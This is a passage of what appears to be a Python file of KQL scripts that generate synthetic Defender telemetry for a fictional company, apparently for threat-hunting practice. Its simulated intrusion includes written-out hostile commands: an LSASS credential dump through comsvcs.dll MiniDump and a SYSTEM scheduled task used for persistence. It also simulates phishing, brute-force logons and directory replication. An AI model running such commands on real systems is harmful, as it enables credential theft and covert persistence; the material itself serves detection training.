        5.0, "fin-sql-02", "updater.exe", "C:\\ProgramData\\updater.exe", "C:\\ProgramData\\updater.exe -s", 6688, "maya.chen", "powershell.exe", 6533, "cmd.exe", 6312, "",
        6.3, "fin-sql-02", "schtasks.exe", "C:\\Windows\\System32\\schtasks.exe", "schtasks /create /tn \"Edge Update Check\" /tr C:\\ProgramData\\updater.exe /sc minute /mo 5 /ru SYSTEM", 6721, "maya.chen", "updater.exe", 6688, "powershell.exe", 6533, "Microsoft Corporation",
        7.8, "fin-sql-02", "rundll32.exe", "C:\\Windows\\System32\\rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\ProgramData\\d.bin full", 6790, "system", "updater.exe", 6688, "powershell.exe", 6533, "Microsoft Corporation",
        -2466.0, "hr-lt-203", "msedge.exe", "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", "\"msedge.exe\" https://login.example.net/verify", 8110, "priya.nair", "OUTLOOK.EXE", 7712, "explorer.exe", 4210, "Microsoft Corporation",
        -2455.0, "hr-lt-203", "wscript.exe", "C:\\Windows\\System32\\wscript.exe", "wscript.exe C:\\Users\\priya.nair\\Downloads\\Invoice_4471.js", 8240, "priya.nair", "msedge.exe", 8110, "OUTLOOK.EXE", 7712, "Microsoft Corporation"]
        | project TimeGenerated = SampleStart + Minute * 1m, DeviceName, FileName, FolderPath, ProcessCommandLine, ProcessId, AccountName, InitiatingProcessFileName, InitiatingProcessCommandLine = InitiatingProcessFileName, InitiatingProcessId, InitiatingProcessParentFileName, InitiatingProcessParentId, ProcessVersionInfoCompanyName = Company),
    (range Hit from 0 to 5 step 1
        | project TimeGenerated = T0 - Hit * 2d - 3h, DeviceName = "eng-lt-118", FileName = "bitsadmin.exe", FolderPath = "C:\\Windows\\System32\\bitsadmin.exe", ProcessCommandLine = "bitsadmin /transfer build https://builds.example.com/agent.zip C:\\build\\agent.zip", ProcessId = tolong(9100 + Hit), AccountName = "omar.haddad", InitiatingProcessFileName = "cmd.exe", InitiatingProcessCommandLine = "cmd.exe /c build.cmd", InitiatingProcessId = tolong(9000), InitiatingProcessParentFileName = "explorer.exe", InitiatingProcessParentId = tolong(4100), ProcessVersionInfoCompanyName = "Microsoft Corporation")
    | extend DeviceId = substring(hash_sha1(DeviceName), 0, 40), AccountUpn = iff(AccountName has ".", strcat(AccountName, "@example.com"), ""), SHA256 = hash_sha256(tolower(FolderPath)), ProcessCreationTime = TimeGenerated, InitiatingProcessCreationTime = TimeGenerated - 5m);
let DeviceNetworkEvents = materialize(
    union
    (SampleDevices
        | mv-expand Day = range(0, iff(DeviceName == "fin-sql-02", 39, 13)) to typeof(int)
        | mv-expand Kind = range(0, 3) to typeof(int)
        | extend Site = dynamic([["teams.microsoft.com","192.0.2.101"],["outlook.office365.com","192.0.2.102"],["news.example.org","192.0.2.140"],["cdn.example.com","192.0.2.150"]])[Kind]
        | project TimeGenerated = T0 - Day * 1d - (hash(strcat(DeviceName, Day, Kind, "net"), 1300)) * 1m, DeviceName, RemoteIP = tostring(Site[1]), RemotePort = 443, RemoteUrl = tostring(Site[0]), InitiatingProcessFileName = iff(Type == "Server", "svchost.exe", "msedge.exe"), InitiatingProcessAccountName = Person, Company = "Microsoft Corporation"),
    (range Beat from 0 to 250 step 1
        | project TimeGenerated = SampleStart + 5m + Beat * 5m + (hash(Beat, 21) - 10) * 1s, DeviceName = "fin-sql-02", RemoteIP = "198.51.100.23", RemotePort = 443, RemoteUrl = "cdn.example.net", InitiatingProcessFileName = "updater.exe", InitiatingProcessAccountName = "system", Company = ""),
    (SampleDevices
        | where Type == "Server"
        | mv-expand Beat = range(0, iff(DeviceName == "fin-sql-02", 960, 71)) to typeof(int)
        | project TimeGenerated = T0 - Beat * 1h - N * 1s, DeviceName, RemoteIP = "10.20.0.60", RemotePort = 8443, RemoteUrl = "health.example.com", InitiatingProcessFileName = "healthagent.exe", InitiatingProcessAccountName = "system", Company = "Contoso Health"),
    (range Beat from 0 to 90 step 1
        | project TimeGenerated = T0 - Beat * 30m + (hash(strcat("sync", Beat), 200)) * 1s, DeviceName = "eng-lt-118", RemoteIP = "192.0.2.77", RemotePort = 443, RemoteUrl = "sync.example.org", InitiatingProcessFileName = "notesync.exe", InitiatingProcessAccountName = "omar.haddad", Company = "Notes Ltd")
    | where TimeGenerated < T0
    | project TimeGenerated, DeviceId = substring(hash_sha1(DeviceName), 0, 40), DeviceName, ActionType = "ConnectionSuccess", RemoteIP, RemotePort = toint(RemotePort), RemoteUrl, RemoteIPType = iff(RemoteIP startswith "10.", "Private", "Public"), LocalPort = toint(50000), Protocol = "Tcp", InitiatingProcessFileName, InitiatingProcessCommandLine = InitiatingProcessFileName, InitiatingProcessId = tolong(iff(InitiatingProcessFileName == "updater.exe", 6688, 4000)), InitiatingProcessAccountName, InitiatingProcessAccountUpn = iff(InitiatingProcessAccountName has ".", strcat(InitiatingProcessAccountName, "@example.com"), ""), InitiatingProcessVersionInfoCompanyName = Company);
let DeviceFileEvents = materialize(
    datatable(Minute:real, DeviceName:string, FileName:string, FolderPath:string, Origin:string, By:string, ByPid:long, Who:string)[
        4.3, "fin-sql-02", "u.dat", "C:\\ProgramData\\u.dat", "https://cdn.example.net/u.dat", "powershell.exe", 6533, "maya.chen",
        4.7, "fin-sql-02", "updater.exe", "C:\\ProgramData\\updater.exe", "", "certutil.exe", 6610, "maya.chen",
        7.9, "fin-sql-02", "d.bin", "C:\\ProgramData\\d.bin", "", "rundll32.exe", 6790, "system",
        610.0, "fin-sql-02", "hr.7z", "C:\\ProgramData\\hr.7z", "", "7z.exe", 6990, "system",
        -2456.0, "hr-lt-203", "Invoice_4471.js", "C:\\Users\\priya.nair\\Downloads\\Invoice_4471.js", "https://login.example.net/verify/Invoice_4471.js", "msedge.exe", 8110, "priya.nair"]
    | project TimeGenerated = SampleStart + Minute * 1m, DeviceId = substring(hash_sha1(DeviceName), 0, 40), DeviceName, ActionType = "FileCreated", FileName, FolderPath, SHA256 = hash_sha256(tolower(FolderPath)), FileOriginUrl = Origin, FileSize = tolong(184320), InitiatingProcessFileName = By, InitiatingProcessId = ByPid, InitiatingProcessAccountName = Who, InitiatingProcessAccountUpn = iff(Who has ".", strcat(Who, "@example.com"), ""));
"""

LOGONS = r"""
let DeviceLogonEvents = materialize(
    union
    (SampleDevices
        | where Type == "Workstation"
        | mv-expand Day = range(0, 13) to typeof(int)
        | project TimeGenerated = startofday(T0) - Day * 1d + 8h + (N % 60) * 1m, DeviceName, AccountName = Person, LogonType = "Interactive", IsLocalAdmin = N % 19 == 3, RemoteIP = "", ActionType = "LogonSuccess", FailureReason = ""),
    (SampleDevices
        | where Type == "Server" and DeviceName !in ("dc-01", "dc-02")
        | mv-expand Who = dynamic(["svc-monitor", "svc-backup"]) to typeof(string)
        | mv-expand Day = range(0, 13) to typeof(int)
        | project TimeGenerated = startofday(T0) - Day * 1d + 2h + (N % 60) * 1m, DeviceName, AccountName = Who, LogonType = "Network", IsLocalAdmin = true, RemoteIP = "10.20.0.60", ActionType = "LogonSuccess", FailureReason = ""),
    (datatable(DeviceName:string, AccountName:string, LogonType:string, IsLocalAdmin:bool, Every:int)[
        "fin-sql-02", "maya.chen", "Network", false, 2,
        "fin-sql-02", "tom.reyes", "RemoteInteractive", true, 3,
        "srv-104", "tom.reyes", "RemoteInteractive", true, 4,
        "srv-110", "omar.haddad", "RemoteInteractive", true, 1,
        "srv-110", "svc-deploy", "Service", true, 1,
        "srv-122", "svc-deploy", "Network", true, 1,
        "it-lt-007", "tom.reyes", "Interactive", true, 1,
        "dc-01", "tom.reyes", "RemoteInteractive", true, 5,
        "dc-01", "svc-backup", "Network", true, 1,
        "dc-02", "svc-backup", "Network", true, 1]
        | mv-expand Day = range(0, 13) to typeof(int)
        | where Day % Every == 0
        | project TimeGenerated = startofday(T0) - Day * 1d + 10h + (hash(strcat(DeviceName, AccountName, Day), 200)) * 1m, DeviceName, AccountName, LogonType, IsLocalAdmin, RemoteIP = "198.18.202.12", ActionType = "LogonSuccess", FailureReason = ""),
    (range Try from 1 to 640 step 1
        | project TimeGenerated = T0 - 30h + Try * 70s, DeviceName = "srv-104", AccountName = tostring(dynamic(["administrator","admin","test","backup","sql"])[toint(Try % 5)]), LogonType = "RemoteInteractive", IsLocalAdmin = false, RemoteIP = strcat("203.0.113.", 120 + Try % 6), ActionType = "LogonFailed", FailureReason = "InvalidUserNameOrPassword"),
    (SampleDevices
        | where Type == "Server"
        | extend TimeGenerated = T0 - 50h + N * 3s
        | project TimeGenerated, DeviceName, AccountName = "svc-scan", LogonType = "Network", IsLocalAdmin = false, RemoteIP = "10.20.0.50", ActionType = "LogonFailed", FailureReason = "InvalidUserNameOrPassword"),
    (print TimeGenerated = T0 - 20.9h, DeviceName = "fin-sql-02", AccountName = "maya.chen", LogonType = "Network", IsLocalAdmin = true, RemoteIP = "10.80.4.19", ActionType = "LogonSuccess", FailureReason = "")
    | where TimeGenerated < T0
    | project TimeGenerated, DeviceId = substring(hash_sha1(DeviceName), 0, 40), DeviceName, ActionType, AccountName, AccountDomain = "example", LogonType, IsLocalAdmin, RemoteIP, RemoteIPType = case(RemoteIP == "", "", RemoteIP startswith "10.", "Private", "Public"), RemoteDeviceName = "", FailureReason, Protocol = "Negotiate");
"""

# Attack surface reduction in audit, antivirus, web protection and USB events.
PROTECTION = r"""
let DeviceEvents = materialize(
    union
    (datatable(ActionType:string, Runs:int, Devices:int, File:string, Path:string, Parent:string, ParentPath:string)[
        "AsrOfficeChildProcessAudited", 46, 21, "splwow64.exe", "C:\\Windows\\splwow64.exe", "EXCEL.EXE", "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
        "AsrOfficeChildProcessAudited", 9, 2, "cmd.exe", "C:\\Windows\\System32\\cmd.exe", "EXCEL.EXE", "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE",
        "AsrPsexecWmiChildProcessAudited", 320, 38, "ccmexec-helper.exe", "C:\\Windows\\CCM\\ccmexec-helper.exe", "WmiPrvSE.exe", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe",
        "AsrPsexecWmiChildProcessAudited", 1, 1, "cmd.exe", "C:\\Windows\\System32\\cmd.exe", "WmiPrvSE.exe", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe",
        "AsrObfuscatedScriptAudited", 27, 1, "build.ps1", "C:\\build\\build.ps1", "powershell.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
        "AsrLsassCredentialTheftBlocked", 74, 30, "lsass.exe", "C:\\Windows\\System32\\lsass.exe", "healthagent.exe", "C:\\Program Files\\Contoso Health\\healthagent.exe",
        "AsrUntrustedExecutableAudited", 61, 14, "notesync.exe", "C:\\Users\\Public\\notesync.exe", "explorer.exe", "C:\\Windows\\explorer.exe",
        "AsrAdobeReaderChildProcessBlocked", 3, 3, "cmd.exe", "C:\\Windows\\System32\\cmd.exe", "AcroRd32.exe", "C:\\Program Files\\Adobe\\AcroRd32.exe",
        "AsrVulnerableSignedDriverAudited", 2, 1, "rtcore64.sys", "C:\\Tools\\rtcore64.sys", "afterburner.exe", "C:\\Tools\\afterburner.exe"]
        | mv-expand Run = range(1, Runs) to typeof(int)
        | extend Pick = toint(Run % Devices)
        | project TimeGenerated = T0 - (hash(strcat(ActionType, File, Run), 13 * 24 * 60)) * 1m, DeviceName = case(File == "cmd.exe" and Parent == "WmiPrvSE.exe", "fin-sql-02", File == "build.ps1", "eng-lt-118", Parent == "afterburner.exe", "lt-1066", ActionType startswith "AsrPsexec" or Parent == "healthagent.exe", strcat("srv-", 100 + Pick), strcat("lt-", 1000 + Pick * 3)), ActionType, FileName = File, FolderPath = Path, ProcessCommandLine = File, InitiatingProcessFileName = Parent, InitiatingProcessFolderPath = ParentPath, AccountName = "", RemoteUrl = "", AdditionalFields = "{}"),
    (datatable(Hours:real, DeviceName:string, ActionType:string, File:string, Path:string, Parent:string, Url:string, Extra:string)[
        61.8, "hr-lt-203", "AntivirusDetection", "Invoice_4471.js", "C:\\Users\\priya.nair\\Downloads\\Invoice_4471.js", "wscript.exe", "", "{\"ThreatName\":\"Trojan:JS/Example.A\",\"WasRemediated\":true}",
        61.9, "hr-lt-203", "SmartScreenUrlWarning", "", "", "msedge.exe", "https://login.example.net/verify", "{\"Experience\":\"Phishing\"}",
        20.6, "fin-sql-02", "TamperingAttempt", "MsMpEng.exe", "C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe", "updater.exe", "", "{\"TamperingAction\":\"Set-MpPreference\",\"Status\":\"Blocked\"}",
        20.5, "fin-sql-02", "ExploitGuardNetworkProtectionAudited", "", "", "updater.exe", "https://cdn.example.net", "{\"ResponseCategory\":\"CommandAndControl\"}",
        140.0, "lt-1040", "AntivirusDetection", "setup_free.exe", "C:\\Users\\kira.adams\\Downloads\\setup_free.exe", "msedge.exe", "", "{\"ThreatName\":\"PUA:Win32/Example\",\"WasRemediated\":true}",
        90.0, "lt-1077", "UsbDriveMounted", "", "", "", "", "{\"DriveLetter\":\"E:\",\"Manufacturer\":\"Example\"}",
        44.0, "lt-1077", "UsbDriveMounted", "", "", "", "", "{\"DriveLetter\":\"E:\",\"Manufacturer\":\"Example\"}"]
        | project TimeGenerated = T0 - Hours * 1h, DeviceName, ActionType, FileName = File, FolderPath = Path, ProcessCommandLine = "", InitiatingProcessFileName = Parent, InitiatingProcessFolderPath = "", AccountName = "", RemoteUrl = Url, AdditionalFields = Extra)
    | extend DeviceId = substring(hash_sha1(DeviceName), 0, 40), SHA256 = hash_sha256(FolderPath), RemoteIP = "", InitiatingProcessCommandLine = InitiatingProcessFileName, InitiatingProcessAccountName = "", AdditionalFields = todynamic(AdditionalFields));
"""

# Two weeks of mail: ordinary traffic, a look-alike phishing run, a vendor let in by an allow entry, a request for a favour,
# and three services that send as example.com, one of which fails DMARC.
MAIL = r"""
let EmailEvents = materialize(
    union
    (SamplePeople
        | mv-expand Day = range(0, 13) to typeof(int)
        | mv-expand Slot = range(0, 4) to typeof(int)
        | extend Seed = hash(strcat("mail", Alias, Day, Slot), 1000)
        | extend Vendor = tostring(dynamic(["printworks.example","northlaw.example","railbooking.example","harbourbank.example","dailybrief.example"])[toint(Seed % 5)])
        | extend Spam = Slot < 4 and Seed % 31 == 4, Out = Slot == 4
        | project TimeGenerated = startofday(T0) - Day * 1d + 7h + Slot * 2h + (Seed % 110) * 1m, Id = strcat("m-", Alias, "-", Day, "-", Slot), Subject = iff(Spam, "You have won a prize", tostring(dynamic(["Order update","Minutes of the meeting","Invoice 2291","Your booking","Weekly news"])[toint(Seed % 5)])), From = iff(Out, Upn, strcat("office", Seed % 9, "@", Vendor)), Show = iff(Out, Alias, strcat("Office ", Seed % 9)), To = iff(Out, strcat("office", Seed % 9, "@", Vendor), Upn), Direction = iff(Out, "Outbound", "Inbound"), Action = iff(Spam, "Junked", "Delivered"), Place = iff(Spam, "Junk folder", iff(Out, "External", "Inbox/folder")), Threat = iff(Spam, "Spam", ""), Detect = iff(Spam, "{\"Spam\":[\"Advanced filter\"]}", ""), OrgAction = "", OrgPolicy = "", Rule = "", Auth = "pass", Sender = "192.0.2.180", First = iff(Seed % 43 == 1, 1, 0), Links = 1, Files = 0, Policy = ""),
    (SamplePeople
        | where N % 4 == 2 or Alias in ("priya.nair", "hana.sato", "liam.walsh", "omar.haddad")
        | extend Seed = hash(strcat("phish", Alias), 100)
        | extend Late = Alias in ("priya.nair", "hana.sato", "liam.walsh", "omar.haddad") or Seed < 62
        | project TimeGenerated = T0 - 62.6h + N * 4s, Id = strcat("phish-", Alias), Subject = "Verify your mailbox before it is closed", From = "service.desk@examp1e.com", Show = "IT Service Desk", To = Upn, Direction = "Inbound", Action = iff(Late, "Delivered", "Blocked"), Place = iff(Late, "Inbox/folder", "Quarantine"), Threat = iff(Late, "", "Phish"), Detect = iff(Late, "", "{\"Phish\":[\"URL detonation reputation\"]}"), OrgAction = "", OrgPolicy = "", Rule = "", Auth = "pass", Sender = "198.51.100.66", First = 1, Links = 1, Files = 0, Policy = iff(Late, "", "Antispam phishing")),
    (SamplePeople
        | where N % 13 == 5
        | project TimeGenerated = T0 - 118h + N * 3s, Id = strcat("remit-", Alias), Subject = "Remittance advice 88213", From = "accounts@supplier.example", Show = "Supplier accounts", To = Upn, Direction = "Inbound", Action = "Delivered", Place = "Inbox/folder", Threat = "Phish", Detect = "{\"Phish\":[\"File detonation reputation\"]}", OrgAction = "Allow", OrgPolicy = "Tenant Allow/Block List", Rule = "", Auth = "pass", Sender = "198.51.100.90", First = 0, Links = 0, Files = 1, Policy = ""),
    (SamplePeople
        | where Department == "Finance" and N % 2 == 0
        | project TimeGenerated = T0 - 33h + N * 11s, Id = strcat("favour-", Alias), Subject = "Quick favour", From = "hugo.dubois.office@freemail.example", Show = "Hugo Dubois", To = Upn, Direction = "Inbound", Action = "Delivered", Place = "Inbox/folder", Threat = "", Detect = "", OrgAction = "", OrgPolicy = "", Rule = "", Auth = "pass", Sender = "198.51.100.91", First = 1, Links = 0, Files = 0, Policy = ""),
    (range N from 1 to 900 step 1
        | extend Person = SamplePerson(N % 120), Tool = toint(N % 3)
        | project TimeGenerated = T0 - (N * 22) * 1m, Id = strcat("self-", N), Subject = tostring(dynamic(["Your payslip is ready","Company news","Ticket update"])[Tool]), From = tostring(dynamic(["payroll@example.com","news@example.com","help@example.com"])[Tool]), Show = tostring(dynamic(["Payroll","Company news","Help desk"])[Tool]), To = strcat(Person, "@example.com"), Direction = "Inbound", Action = "Delivered", Place = iff(Tool == 1 and N % 4 == 0, "Junk folder", "Inbox/folder"), Threat = "", Detect = "", OrgAction = "", OrgPolicy = "", Rule = iff(Tool == 1, "Company news skips filtering", ""), Auth = tostring(dynamic(["pass","fail","pass"])[Tool]), Sender = tostring(dynamic(["192.0.2.201","192.0.2.202","192.0.2.203"])[Tool]), First = 0, Links = 1, Files = 0, Policy = ""),
    (range N from 1 to 5 step 1
        | project TimeGenerated = T0 - 52h + N * 7m, Id = strcat("benefit-", N), Subject = "Benefits enrolment 2027", From = "hr@example-benefits.test", Show = "Benefits team", To = strcat(SamplePerson(N * 11), "@example.com"), Direction = "Inbound", Action = "Blocked", Place = "Quarantine", Threat = "Phish", Detect = "{\"Phish\":[\"Impersonation domain\"]}", OrgAction = "", OrgPolicy = "", Rule = "", Auth = "fail", Sender = "198.51.100.64", First = 0, Links = 0, Files = 0, Policy = "Anti-phishing spoof"),
    (range N from 1 to 14 step 1
        | project TimeGenerated = T0 - 160h + N * 2h, Id = strcat("spoof-", N), Subject = "Updated bank details", From = "finance@example.com", Show = "Finance", To = strcat(SamplePerson(N * 7), "@example.com"), Direction = "Inbound", Action = "Blocked", Place = "Quarantine", Threat = "Phish", Detect = "{\"Phish\":[\"Spoof DMARC\"]}", OrgAction = "", OrgPolicy = "", Rule = "", Auth = "fail", Sender = "198.51.100.77", First = 0, Links = 0, Files = 0, Policy = "Anti-phishing spoof")
    | where TimeGenerated < T0
    | project TimeGenerated, NetworkMessageId = Id, Subject, SenderFromAddress = From, SenderFromDomain = tostring(split(From, "@")[1]), SenderDisplayName = Show, SenderMailFromDomain = iff(Sender == "192.0.2.202", "bounce.mailer.example", tostring(split(From, "@")[1])), SenderIPv4 = Sender, RecipientEmailAddress = To, RecipientDomain = tostring(split(To, "@")[1]), EmailDirection = Direction, DeliveryAction = Action, DeliveryLocation = Place, LatestDeliveryLocation = "", LatestDeliveryAction = "", ThreatTypes = Threat, ThreatNames = "", DetectionMethods = Detect, ConfidenceLevel = "", EmailAction = iff(Action == "Blocked", "Send to quarantine", ""), EmailActionPolicy = Policy, OrgLevelAction = OrgAction, OrgLevelPolicy = OrgPolicy, UserLevelAction = "", UserLevelPolicy = "", ExchangeTransportRule = Rule, Connectors = "", AuthenticationDetails = strcat("{\"SPF\":\"", iff(Sender == "192.0.2.202", "pass", Auth), "\",\"DKIM\":\"", iff(Auth == "pass", "pass", "none"), "\",\"DMARC\":\"", Auth, "\",\"CompAuth\":\"", iff(Sender == "192.0.2.202", "pass", Auth), "\"}"), IsFirstContact = toint(First), UrlCount = toint(Links), AttachmentCount = toint(Files), EmailClusterId = hash(strcat(From, Subject)));
let EmailPostDeliveryEvents = materialize(EmailEvents
    | where NetworkMessageId startswith "phish-" and DeliveryAction == "Delivered" and hash(NetworkMessageId, 8) != 3 and RecipientEmailAddress !startswith "omar"
    | project TimeGenerated = TimeGenerated + 3h + hash(NetworkMessageId, 50) * 1m, NetworkMessageId, RecipientEmailAddress, Action = "Moved to quarantine", ActionType = "Phish ZAP", ActionTrigger = "SpecialAction", ActionResult = "Success", DeliveryLocation = "Quarantine", ThreatTypes = "Phish");
let EmailUrlInfo = materialize(EmailEvents
    | where UrlCount > 0
    | extend Url = iff(NetworkMessageId startswith "phish-", "https://login.example.net/verify", strcat("https://www.", SenderFromDomain, "/"))
    | project TimeGenerated, NetworkMessageId, Url, UrlDomain = tostring(parse_url(Url).Host), UrlLocation = "Body");
let EmailAttachmentInfo = materialize(EmailEvents
    | where AttachmentCount > 0
    | project TimeGenerated, NetworkMessageId, RecipientEmailAddress, FileName = "Remittance_88213.html", FileType = "html", SHA256 = hash_sha256("remittance"), ThreatTypes, ThreatNames, SenderFromAddress);
let UrlClickEvents = materialize(
    datatable(Minutes:int, Alias:string, ActionType:string, Through:bool, Ip:string, Workload:string)[
        9, "priya.nair", "ClickAllowed", false, "198.18.201.12", "Email",
        14, "liam.walsh", "ClickAllowed", false, "198.18.204.12", "Email",
        31, "hana.sato", "ClickBlocked", false, "198.18.205.12", "Email",
        52, "carla.moreau", "ClickBlocked", true, "198.18.2.12", "Email",
        75, "grace.patel", "ClickBlocked", false, "198.18.6.16", "Teams"]
    | project TimeGenerated = T0 - 62.6h + Minutes * 1m, Url = "https://login.example.net/verify", ActionType, AccountUpn = strcat(Alias, "@example.com"), Workload, NetworkMessageId = iff(Workload == "Email", strcat("phish-", Alias), ""), IPAddress = Ip, ThreatTypes = iff(ActionType == "ClickBlocked", "Phish", ""), IsClickedThrough = Through, AppName = "");
"""

# What domain controllers saw: normal Kerberos, old habits, a look round and a change to a powerful group.
IDENTITY = r"""
let IdentityLogonEvents = materialize(
    union
    (SamplePeople
        | mv-expand Day = range(0, 13) to typeof(int)
        | mv-expand Hit = range(0, 1) to typeof(int)
        | extend Seed = hash(strcat("id", Alias, Day, Hit), 1000)
        | project TimeGenerated = startofday(T0) - Day * 1d + 8h + (Seed % 540) * 1m, AccountName = Alias, DeviceName = tolower(Laptop), Target = tostring(dynamic(["srv-101","srv-107","srv-112","srv-118"])[toint(Seed % 4)]), Protocol = iff(N % 29 == 4 or Alias == "liam.walsh", "Ntlm", "Kerberos"), LogonType = "Resource access", ActionType = "LogonSuccess", FailureReason = ""),
    (datatable(AccountName:string, DeviceName:string, Target:string, Protocol:string, LogonType:string, PerDay:int)[
        "svc-print", "print-hub", "dc-01", "Ldap", "LDAP cleartext", 6,
        "svc-scan", "scan-01", "dc-02", "Ldap", "LDAP cleartext", 3,
        "svc-sql", "fin-sql-02", "srv-107", "Ntlm", "Resource access", 5,
        "svc-legacy", "srv-131", "srv-118", "Ntlm", "Credentials validation", 12,
        "svc-backup", "bkp-01", "dc-01", "Kerberos", "Resource access", 4,
        "svc-deploy", "srv-110", "srv-122", "Kerberos", "Resource access", 3,
        "tom.reyes", "it-lt-007", "dc-01", "Kerberos", "Remote desktop", 1]
        | mv-expand Day = range(0, 13) to typeof(int)
        | mv-expand Hit = range(1, 12) to typeof(int)
        | where Hit <= PerDay
        | project TimeGenerated = startofday(T0) - Day * 1d + 1h + Hit * 97m, AccountName, DeviceName, Target, Protocol, LogonType, ActionType = "LogonSuccess", FailureReason = ""),
    (range N from 0 to 59 step 1
        | project TimeGenerated = T0 - 20.2h + N * 9s, AccountName = SamplePerson(N), DeviceName = "fin-sql-02", Target = "dc-01", Protocol = "Kerberos", LogonType = "Credentials validation", ActionType = iff(N % 20 == 7, "LogonSuccess", "LogonFailed"), FailureReason = iff(N % 20 == 7, "", "WrongPassword"))
    | where TimeGenerated < T0
    | project TimeGenerated, ActionType, Application = "Active Directory", LogonType, Protocol, FailureReason, AccountName, AccountDomain = "example.com", AccountUpn = strcat(AccountName, "@example.com"), AccountDisplayName = AccountName, DeviceName, DeviceType = "", OSPlatform = "", IPAddress = "", DestinationDeviceName = "dc-01", TargetDeviceName = Target, Location = "", AdditionalFields = dynamic({}));
let IdentityQueryEvents = materialize(
    union
    (range N from 1 to 160 step 1
        | project TimeGenerated = T0 - 20.7h + N * 2s, ActionType = iff(N % 3 == 0, "SAMR query", "LDAP query"), QueryType = iff(N % 3 == 0, "QueryGroup", "EnumerateUsers"), QueryTarget = case(N % 9 == 0, "Domain Admins", N % 9 == 3, "Enterprise Admins", N % 9 == 6, "Backup Operators", strcat("OU-", N % 14)), Query = iff(N % 3 == 0, "", "(&(objectCategory=person)(servicePrincipalName=*))"), AccountName = "maya.chen", DeviceName = "fin-sql-02"),
    (range N from 1 to 280 step 1
        | project TimeGenerated = T0 - N * 70m, ActionType = "LDAP query", QueryType = "EnumerateUsers", QueryTarget = strcat("OU-", N % 5), Query = "(objectClass=user)", AccountName = "svc-monitor", DeviceName = "srv-103"),
    (range N from 1 to 40 step 1
        | project TimeGenerated = T0 - N * 8h, ActionType = "SAMR query", QueryType = "QueryUser", QueryTarget = SamplePerson(N), Query = "", AccountName = "tom.reyes", DeviceName = "it-lt-007")
    | project TimeGenerated, ActionType, QueryType, QueryTarget, Query, Protocol = iff(ActionType == "SAMR query", "Samr", "Ldap"), AccountName, AccountUpn = strcat(AccountName, "@example.com"), DeviceName, IPAddress = "", DestinationDeviceName = "dc-01");
let IdentityDirectoryEvents = materialize(
    datatable(Hours:real, ActionType:string, Who:string, Target:string, Device:string, Extra:string)[
        2.4, "Group Membership changed", "tom.reyes", "svc-report", "it-lt-007", "{\"TO.GROUP\":\"Domain Admins\"}",
        19.8, "Private Data Retrieval", "maya.chen", "", "fin-sql-02", "{}",
        20.1, "Directory Services replication", "maya.chen", "", "fin-sql-02", "{}",
        28.0, "Group Membership changed", "tom.reyes", "hugo.dubois", "it-lt-007", "{\"TO.GROUP\":\"VPN users\"}",
        50.0, "Account Password Never Expires changed", "tom.reyes", "svc-print", "it-lt-007", "{\"TO Account Password Never Expires\":\"True\"}",
        73.0, "Account Delegation changed", "tom.reyes", "srv-131", "it-lt-007", "{\"TO AccountDelegation\":\"Unconstrained\"}",
        96.0, "Security Principal created", "tom.reyes", "svc-report", "it-lt-007", "{}",
        120.0, "Account Supported Encryption Types changed", "tom.reyes", "svc-legacy", "it-lt-007", "{\"TO AccountSupportedEncryptionTypes\":\"Rc4Hmac\"}",
        170.0, "Service creation", "svc-deploy", "", "srv-110", "{\"ServiceName\":\"deploy-agent\"}",
        210.0, "Group Membership changed", "tom.reyes", "diego.luna", "it-lt-007", "{\"TO.GROUP\":\"Server operators\"}"]
    | project TimeGenerated = T0 - Hours * 1h, ActionType, Application = "Active Directory", AccountName = Who, AccountUpn = strcat(Who, "@example.com"), AccountDisplayName = Who, TargetAccountUpn = iff(isempty(Target), "", strcat(Target, "@example.com")), TargetAccountDisplayName = Target, TargetDeviceName = "", DeviceName = Device, IPAddress = "", DestinationDeviceName = "dc-01", AdditionalFields = todynamic(Extra));
let IdentityInfo = materialize(
    union
    (SamplePeople | project TimeGenerated = T0 - 1d, AccountUPN = Upn, AccountDisplayName = replace_string(Alias, ".", " "), Department, JobTitle = Job, Manager = "", AssignedRoles = iff(Alias == "tom.reyes", dynamic(["Global Administrator"]), dynamic([])), GroupMembership = iff(Alias == "tom.reyes", dynamic(["Domain Admins","Server operators"]), dynamic([])), IsAccountEnabled = true),
    (datatable(Name:string, Groups:dynamic)["svc-backup", dynamic(["Backup Operators"]), "svc-deploy", dynamic(["Server operators"]), "svc-sql", dynamic([]), "svc-print", dynamic([]), "svc-legacy", dynamic([]), "svc-monitor", dynamic([]), "svc-scan", dynamic([])]
        | project TimeGenerated = T0 - 1d, AccountUPN = strcat(Name, "@example.com"), AccountDisplayName = Name, Department = "IT", JobTitle = "Service account", Manager = "", AssignedRoles = dynamic([]), GroupMembership = Groups, IsAccountEnabled = true));
"""

# Cloud apps: sharing, apps that act for people, admin changes, and what Copilot was given to read.
CLOUDAPPS = r"""
let CloudAppEvents = materialize(
    union
    (SamplePeople
        | mv-expand Day = range(0, 13) to typeof(int)
        | mv-expand Hit = range(0, 3) to typeof(int)
        | extend Seed = hash(strcat("app", Alias, Day, Hit), 1000)
        | extend App = tostring(dynamic(["Microsoft SharePoint Online","Microsoft OneDrive for Business","Microsoft Teams","Microsoft Exchange Online"])[toint(Seed % 4)])
        | project TimeGenerated = startofday(T0) - Day * 1d + 8h + (Seed % 560) * 1m, App, ActionType = case(App has "Teams", "MessageSent", App has "Exchange", "MailItemsAccessed", Seed % 3 == 0, "FileDownloaded", "FileAccessed"), Who = Alias, Ip = iff(Seed % 5 < 3, "192.0.2.10", Home), CountryCode = Country, ISP = "Example Broadband", Object = strcat("Plan-", Seed, ".docx"), OAuthAppId = "", Admin = false, Uncommon = "[]", Last = "{}", Raw = "{}", External = false),
    (datatable(Hours:real, App:string, ActionType:string, Who:string, Ip:string, CountryCode:string, ISP:string, Object:string, OAuthAppId:string, Admin:bool, Uncommon:string, Last:string, Raw:string)[
        178.2, "Microsoft 365", "UserLoggedIn", "maya.chen", "203.0.113.77", "NL", "Example Hosting", "", "", false, "[\"ISP\",\"CountryCode\",\"UserAgent\"]", "{\"ISP\":\"-1\",\"CountryCode\":\"-1\"}", "{}",
